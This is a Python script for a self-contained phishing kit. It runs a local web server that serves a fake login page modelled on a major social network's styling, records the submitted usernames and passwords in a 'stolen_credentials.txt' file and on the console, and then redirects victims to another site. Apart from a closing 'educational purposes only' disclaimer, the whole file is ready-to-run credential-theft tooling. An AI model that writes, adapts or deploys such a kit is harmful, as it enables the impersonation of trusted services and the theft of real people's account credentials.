import os
import http.server
import socketserver
import urllib.parse

# Configuration
PHISHING_SITE_DIR = "phishing_site"
CREDENTIAL_LOG_FILE = "stolen_credentials.txt"
REDIRECT_URL = "https://www.example.com"  # URL to redirect to after credential capture

# HTML for a fake login page (simplified example)
FAKE_LOGIN_HTML = f"""
<!DOCTYPE html>
<html>
<head>
    <title>Login</title>
    <style>
        body {{ font-family: Arial, sans-serif; background-color: #f0f2f5; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }}
        .login-container {{ background-color: #fff; padding: 20px; border-radius: 8px; box-shadow: 0 2px 4px rgba(0, 0, 0, .1), 0 8px 16px rgba(0, 0, 0, .1); width: 350px; text-align: center; }}
        h2 {{ color: #1c1e21; margin-bottom: 20px; }}
        input[type="text"], input[type="password"] {{ width: calc(100% - 20px); padding: 10px; margin-bottom: 15px; border: 1px solid #dddfe2; border-radius: 6px; font-size: 17px; }}
        input[type="submit"] {{ width: 100%; padding: 12px; background-color: #1877f2; color: white; border: none; border-radius: 6px; font-size: 17px; font-weight: bold; cursor: pointer; }}
        input[type="submit"]:hover {{ background-color: #166fe5; }}
        .signup-link {{ margin-top: 15px; font-size: 14px; }}
        .signup-link a {{ color: #1877f2; text-decoration: none; }}
    </style>
</head>
<body>
    <div class="login-container">
        <h2>Log In</h2>
        <form action="/login" method="POST">
            <input type="text" name="username" placeholder="Email or Phone" required>
            <input type="password" name="password" placeholder="Password" required>
            <input type="submit" value="Log In">
        </form>
        <div class="signup-link">
            <a href="#">Forgot password?</a>
            <hr style="margin: 20px 0;">
            <a href="#">Create New Account</a>
        </div>
    </div>
</body>
</html>
"""

class PhishingHandler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/' or self.path == '/index.html':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(FAKE_LOGIN_HTML.encode())
        else:
            super().do_GET()

    def do_POST(self):
        if self.path == '/login':
            content_length = int(self.headers['Content-Length'])
            post_data = self.rfile.read(content_length).decode('utf-8')
            credentials = urllib.parse.parse_qs(post_data)

            username = credentials.get('username', [''])[0]
            password = credentials.get('password', [''])[0]

            print(f"[+] Captured Credentials: Username: {username}, Password: {password}")

            with open(CREDENTIAL_LOG_FILE, 'a') as f:
                f.write(f"Username: {username}, Password: {password}\n")

            self.send_response(302)  # Redirect
            self.send_header('Location', REDIRECT_URL)
            self.end_headers()
        else:
            self.send_response(404)
            self.end_headers()

def run_phishing_server(port=8080):
    if not os.path.exists(PHISHING_SITE_DIR):
        os.makedirs(PHISHING_SITE_DIR)

    # Create a dummy index.html in the phishing_site directory
    with open(os.path.join(PHISHING_SITE_DIR, "index.html"), "w") as f:
        f.write(FAKE_LOGIN_HTML)

    os.chdir(PHISHING_SITE_DIR) # Change to the directory where the phishing site is

    with socketserver.TCPServer(("", port), PhishingHandler) as httpd:
        print(f"[*] Phishing server running on port {port}...")
        print(f"[*] Captured credentials will be saved to {os.path.abspath(CREDENTIAL_LOG_FILE)}")
        print(f"[*] After capture, victims will be redirected to {REDIRECT_URL}")
        try:
            httpd.serve_forever()
        except KeyboardInterrupt:
            print("\n[-] Phishing server stopped.")

if __name__ == "__main__":
    print("\nWARNING: This tool is for educational and research purposes only. Unauthorized use of phishing kits for malicious activities is illegal and unethical. The creator is not responsible for any misuse.")
    run_phishing_server()